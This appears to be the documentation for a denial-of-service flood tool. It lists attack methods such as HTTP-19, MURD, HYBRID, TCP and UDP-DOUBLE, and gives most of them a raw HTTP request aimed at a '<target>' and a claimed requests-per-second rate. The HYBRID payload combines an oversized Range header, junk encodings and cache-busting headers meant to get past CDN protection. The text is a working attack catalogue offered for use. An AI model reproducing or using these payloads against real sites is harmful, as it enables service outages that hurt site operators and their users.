# HTTP-19
* PACKET `GET /<random> HTTP/1.1\nHost: <target>\n\n\r\r`
* ATTACK DETAILS
  * RP/S 100K+ ( up to your internet )

# HANDSHAKE
* PACKET `GET /<random> HTTP/1.1\nHost: <target>\n\n\r\r`
* ATTACK DETAILS
  * RP/S 1k+ ( up to your internet )

# MURD
* PACKET `GET /<random> HTTP/1.1\r\nHost: <target>\r\nCache-Control: no-cache\r\npragma: no-cache\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.100 Safari/537.36 PTST/190628.140653\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\r\nSec-Fetch-Site: same-origin\r\nSec-GPC: 1\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Dest: document\r\nUpgrade-Insecure-Requests: 1\r\nTe: trailers\r\nConnection: Keep-Alive\r\n\r\n`
* ATTACK DETAILS
  * RP/S 1k+ ( up to your internet )
  * Keep Connection

# MURD-PROXY
* PACKET `LIKE MURD`
* ATTACK DETAILS
  * RP/S ???? ( up to your internet )

# MURD-OPT
* PACKET `GET /<random> HTTP/1.1\nHost: <target>\nCache-Control: no-cache\npragma: no-cache\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.100 Safari/537.36 PTST/190628.140653\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\nSec-Fetch-Site: same-origin\nSec-GPC: 1\nSec-Fetch-Mode: navigate\nSec-Fetch-Dest: document\nUpgrade-Insecure-Requests: 1\nTe: trailers\nConnection: Keep-Alive\n\n\r\r`
* ATTACK DETAILS
  * RP/S 1k+ ( up to your internet )
  * Keep Connection

# HYBRID
* PACKET `GET /<random> HTTP/1.1\r\nHost: <target>\r\nX-HTTP-Method-Override: POST\r\nAuthorization: Basic MTox\r\nRange: bytes=18-18446744073709551615\r\nAccept-Encoding: AAAAAAAAAAAAAAAAAAAAAAAA, BBBBBBcccACCCACACATTATTATAASDFADFAFSDDAHJSKSKKSKKSKJHHSHHHAY&AU&**SISODDJJDJJDJJJDJJSU**S, RRARRARYYYATTATTTTATTATTATSHHSGGUGFURYTIUHSLKJLKJMNLSJLJLJSLJJLJLKJHJVHGF, TTYCTCTTTCGFDSGAHDTUYGKJHJLKJHGFUTYREYUTIYOUPIOOLPLMKNLIJOPKOLPKOPJLKOP, OOOAOAOOOAOOAOOOAOOOAOOOAOO, ****************************stupiD, doar-e, ftw, imo, *, ,\r\nCache-Control: public, max-age=24400, s-maxage=84000, proxy-revalidate, must-revalidate, no-cache, no-store, ,\r\npragma: public, max-age=24400, s-maxage=84000, proxy-revalidate, must-revalidate, no-cache, no-store, ,\r\nCloudflare-CDN-Cache-Control: max-age=24400\r\nCDN-Cache-Control: max-age=18000\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.100 Safari/537.36 PTST/190628.140653\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9\r\nSec-Fetch-Site: same-origin\r\nSec-GPC: 1\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Dest: document\r\nUpgrade-Insecure-Requests: 1\r\nTe: trailers\r\nConnection: Keep-Alive\r\n\r\n`
* ATTACK DETAILS
  * RP/S 1k+ ( up to your internet )

# RAPID-FAST
* PACKET `GET /<random> HTTP/1.1\nHost: <target>\nConnection: Keep-Alive\n\n\r\r`
* ATTACK DETAILS
  * RP/S 1k+ ( up to your internet )

# LOIC
* PACKET `I Don't know Requests`
* ATTACK DETAILS
  * RP/S 10+ ( up to your internet )

# TCP
* PACKET `<random_bytes>`
* ATTACK DETAILS
  * BANDWIDTH 100mbp+ ( up to your internet )

# UDP-DOUBLE
* PACKET `HTTP/1.1 200 OK\r\nThis it My Content`
* ATTACK DETAILS
  * BANDWIDTH 90mbp+ ( up to your internet )